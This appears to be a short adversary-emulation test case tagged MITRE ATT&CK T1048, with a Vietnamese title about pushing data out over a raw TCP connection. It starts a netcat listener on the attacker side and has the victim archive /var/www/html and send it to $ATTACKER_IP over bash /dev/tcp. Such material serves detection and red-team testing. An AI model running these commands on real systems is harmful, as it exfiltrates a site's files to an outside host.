# id: H-T1048-netcat-exfil
# attack: T1048
# tactic: exfiltration
# name: Đẩy dữ liệu ra ngoài bằng kết nối TCP thô (bash /dev/tcp, cổng 8001)
# executor: victim-user
@attacker-bg: timeout 15 nc -lnp 8001 >/dev/null 2>&1
sleep 1
tar cz /var/www/html 2>/dev/null > /dev/tcp/$ATTACKER_IP/8001 || true
